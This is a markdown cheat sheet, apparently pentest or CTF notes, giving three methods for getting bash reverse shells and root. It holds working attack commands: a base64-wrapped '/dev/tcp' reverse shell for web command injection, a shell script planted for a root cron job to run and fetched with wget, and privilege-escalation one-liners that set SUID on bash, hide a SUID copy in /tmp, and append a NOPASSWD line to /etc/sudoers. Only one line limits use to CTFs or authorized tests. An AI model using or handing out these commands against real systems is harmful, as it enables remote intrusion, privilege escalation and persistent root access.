# Bash Reverse Shell

Use this bash reverse shell in CTFs or authorized ethical hacking engagements only.

## Method 1: Command/OS Injection via Web App
<details>
<summary>View Full Steps</summary>

## Usage
Run the below command on your local box (assuming Linux) and fill in your local IP (tun0) and port:
```bash
echo 'bash -i >& /dev/tcp/IP/PORT 0>&1' | base64
```
2. Insert the base64 data into the below command:
```bash
bash -c '{echo,PASTE_BASE64_HERE}|{base64,-d}|bash'
```
3. URL-encode the above command in Burp's **Decoder** and copy the output

4. Start a netcat listener on any available port.

```bash

nc -lvnp PORT

```

5. Paste the data into Burp's **Repeater** and forward the request

If you go to your netcat listener you should have a working bash shell.

If you want to upgrade to a full bash shell and the system has python installed natively run:

```bash

python3 -c 'import pty; pty.spawn("/bin/bash")'

```
</details>

## Method 2: Privilege Escalation with Established User Session
<details>
<summary>View Full Steps</summary>

## Usage
Copy the bash code block below into a new file and save it.

```bash
#!/bin/bash
#name.sh

bash -c 'bash -i >& /dev/tcp/REMOTE_IP/PORT 0>&1'

```

Make sure to match the name of the file to the expected name in the abused privilege escalation cron job or script. 

2. Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

3. Start a Python HTTP server on any available port.
```bash
python3 -m http.server PORT
```

4. As your low privileged user navigate to the `/tmp` folder and import the reverse shell script using `wget` from your local machine's IP.

5. Run the exploited script that depends on your reverse shell or wait for a cron job to execute to establish a session as a higher-level user on your netcat listener.

If you want to upgrade to a full bash shell and the system has python installed natively run:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
</details>

This covers both common CTF methods of using reverse bash shells.

## Method 3: Single-line injection into a root-run script
<details>
<summary>View Full Steps</summary>

## Usage
When a `.sh` file runs as root through cron, a sudo rule, or a service, add one of these single lines. A bare `/bin/bash` is useless from cron because there is no terminal to land in, so leave a SUID binary or a sudoers entry you can use afterwards.

Set SUID on bash, then run `/bin/bash -p` for a root shell:

```bash
chmod +s /bin/bash
```

Copy it first in a shared lab so `/bin/bash` stays intact, then run `/tmp/.b -p`:

```bash
cp /bin/bash /tmp/.b;chmod +s /tmp/.b
```

Add a sudoers line for your user, swap LOWUSER, then run `sudo su`:

```bash
echo 'LOWUSER ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers
```

Reverse shell when you would rather catch it live:

```bash
bash -i >& /dev/tcp/IP/PORT 0>&1
```
</details>
